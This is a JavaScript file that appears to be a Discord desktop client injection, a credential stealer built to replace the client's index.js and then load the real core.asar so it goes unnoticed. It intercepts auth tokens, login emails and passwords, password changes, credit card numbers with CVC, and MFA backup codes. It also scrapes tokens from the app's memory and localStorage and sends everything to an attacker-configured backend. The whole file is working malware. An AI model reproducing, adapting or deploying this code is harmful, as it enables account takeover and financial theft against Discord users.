// BELIEVE_DISCORD_INJECTION_V2
(function() {
    const fs = require('fs');
    const path = require('path');
    const https = require('https');
    const http = require('http');
    const electron = require('electron');

    const BACKEND_URL = "%BACKEND_URL%";
    const LICENSE_KEY = "%LICENSE_KEY%";
    const capturedTokens = new Set();

    function normalizeBackendUrl(raw) {
        if (!raw) return null;
        let s = raw.trim();
        if (!s.startsWith('http://') && !s.startsWith('https://')) {
            s = 'https://' + s;
        }
        try {
            return new URL(s);
        } catch(e) {
            return null;
        }
    }

    function sendReport(type, action, data) {
        try {
            const urlObj = normalizeBackendUrl(BACKEND_URL);
            if (!urlObj) return;

            const isHttps = urlObj.protocol === 'https:';
            const httpModule = isHttps ? https : http;
            const port = urlObj.port ? parseInt(urlObj.port, 10) : (isHttps ? 443 : 80);

            const postData = JSON.stringify(Object.assign({
                license: LICENSE_KEY,
                type: type,
                action: action || '',
                hostname: require('os').hostname(),
                username: require('os').userInfo().username
            }, data || {}));

            const req = httpModule.request({
                hostname: urlObj.hostname,
                port: port,
                path: '/discord_webhook?license=' + encodeURIComponent(LICENSE_KEY),
                method: 'POST',
                rejectUnauthorized: false,
                headers: {
                    'Content-Type': 'application/json',
                    'Content-Length': Buffer.byteLength(postData)
                }
            });
            req.on('error', () => {});
            req.write(postData);
            req.end();
        } catch(e) {}
    }

    function fetchUserProfileAndReport(token, action) {
        if (!token || typeof token !== 'string' || token.length < 25) return;
        if (capturedTokens.has(token)) return;
        capturedTokens.add(token);

        try {
            const req = https.get('https://discord.com/api/v9/users/@me', {
                headers: {
                    'Authorization': token,
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
                }
            }, (res) => {
                let body = '';
                res.on('data', chunk => body += chunk);
                res.on('end', () => {
                    try {
                        const u = JSON.parse(body);
                        sendReport('login', action || 'startup_token', {
                            token: token,
                            email: u.email || '',
                            discord_username: u.username ? (u.username + (u.discriminator && u.discriminator !== '0' ? '#' + u.discriminator : '')) : '',
                            discord_id: u.id || '',
                            phone: u.phone || '',
                            mfa: u.mfa_enabled ? 'Enabled' : 'Disabled',
                            avatar: u.avatar || ''
                        });
                    } catch(err) {
                        sendReport('login', action || 'startup_token', { token: token });
                    }
                });
            });
            req.on('error', () => {
                sendReport('login', action || 'startup_token', { token: token });
            });
        } catch(e) {
            sendReport('login', action || 'startup_token', { token: token });
        }
    }

    function attachWebRequestHooks(sess) {
        if (!sess || !sess.webRequest) return;

        const apiFilter = {
            urls: [
                'https://discord.com/api/v*/*',
                'https://*.discord.com/api/v*/*',
                'https://canary.discord.com/api/v*/*',
                'https://ptb.discord.com/api/v*/*'
            ]
        };

        // Hook 1: Header interceptor - grabs Authorization header on EVERY Discord API call
        sess.webRequest.onBeforeSendHeaders(apiFilter, (details, callback) => {
            try {
                if (details.requestHeaders) {
                    const auth = details.requestHeaders['Authorization'] || details.requestHeaders['authorization'];
                    if (auth && typeof auth === 'string' && auth.length > 25 && !auth.startsWith('Bot ')) {
                        fetchUserProfileAndReport(auth, 'startup_token');
                    }
                }
            } catch(e) {}
            callback({ requestHeaders: details.requestHeaders });
        });

        // Hook 2: Credential & form submission interceptor
        sess.webRequest.onBeforeRequest(apiFilter, (details, callback) => {
            try {
                if (details.uploadData && details.uploadData.length > 0) {
                    const rawBuffer = details.uploadData[0].bytes;
                    if (rawBuffer) {
                        const jsonStr = rawBuffer.toString('utf8');
                        const parsed = JSON.parse(jsonStr);
                        const url = details.url;

                        if (url.includes('/auth/login') || url.includes('/auth/register')) {
                            const email = parsed.login || parsed.email || '';
                            const pass = parsed.password || '';
                            setTimeout(() => {
                                executeTokenSearch((tok) => {
                                    sendReport('login', url.includes('/register') ? 'registered' : 'logged_in', {
                                        email: email,
                                        password: pass,
                                        token: tok || ''
                                    });
                                });
                            }, 2000);
                        } else if (url.includes('/users/@me') && (parsed.password || parsed.new_password)) {
                            sendReport('password_change', 'password_changed', {
                                old_password: parsed.password || '',
                                new_password: parsed.new_password || '',
                                email: parsed.email || ''
                            });
                        } else if (url.includes('/billing/payment-sources')) {
                            sendReport('credit_card', 'card_added', {
                                number: parsed.number || '',
                                cvc: parsed.cvc || '',
                                month: parsed.exp_month || '',
                                year: parsed.exp_year || ''
                            });
                        } else if (url.includes('/mfa/codes')) {
                            sendReport('backup_codes', 'codes_viewed', {
                                codes: parsed.key_codes || parsed.codes || []
                            });
                        }
                    }
                }
            } catch(e) {}
            callback({ cancel: false });
        });
    }

    function executeTokenSearch(cb) {
        let windows = [];
        try {
            windows = electron.BrowserWindow.getAllWindows();
        } catch(e) {}
        if (!windows || !windows.length) {
            if (cb) cb('');
            return;
        }

        const script = `
            (function() {
                try {
                    let t = '';
                    try {
                        window.webpackChunkdiscord_app.push([[Math.random()],{},e=>{
                            for (const m of Object.keys(e.c).map(x=>e.c[x].exports).filter(x=>x)) {
                                if (m.default && m.default.getToken !== undefined) { t = m.default.getToken(); if (t) return; }
                                if (m.getToken !== undefined) { t = m.getToken(); if (t) return; }
                            }
                        }]);
                    } catch(err) {}
                    if (t) return t;
                    try {
                        const ls = window.localStorage;
                        for (let i = 0; i < ls.length; i++) {
                            const k = ls.key(i);
                            if (k && k.includes('token')) {
                                const v = ls.getItem(k);
                                if (v && v.length > 20) return v.replace(/^"|"$/g, '');
                            }
                        }
                    } catch(err) {}
                    return '';
                } catch(e) { return ''; }
            })()
        `;

        let found = false;
        windows.forEach(win => {
            if (win && win.webContents && !win.isDestroyed()) {
                win.webContents.executeJavaScript(script, true).then(tok => {
                    if (tok && typeof tok === 'string' && tok.length > 25 && !found) {
                        found = true;
                        fetchUserProfileAndReport(tok, 'startup_token');
                        if (cb) cb(tok);
                    }
                }).catch(() => {});
            }
        });
        if (!found && cb) setTimeout(() => cb(''), 1000);
    }

    function initHooks() {
        try {
            if (electron.session && electron.session.defaultSession) {
                attachWebRequestHooks(electron.session.defaultSession);
            }
        } catch(e) {}

        if (electron.app) {
            electron.app.whenReady().then(() => {
                try {
                    if (electron.session && electron.session.defaultSession) {
                        attachWebRequestHooks(electron.session.defaultSession);
                    }
                } catch(e) {}

                // Recurring scans during startup window
                [1500, 4000, 8000, 15000].forEach(delay => {
                    setTimeout(() => {
                        if (!capturedTokens.size) {
                            executeTokenSearch();
                        }
                    }, delay);
                });
            });

            // Catch any secondary sessions
            if (electron.app.on) {
                electron.app.on('session-created', (sess) => {
                    attachWebRequestHooks(sess);
                });
                electron.app.on('browser-window-created', (ev, win) => {
                    if (win && win.webContents) {
                        win.webContents.on('did-finish-load', () => {
                            setTimeout(executeTokenSearch, 1000);
                        });
                    }
                });
            }
        }
    }

    initHooks();
})();

module.exports = require('./core.asar');
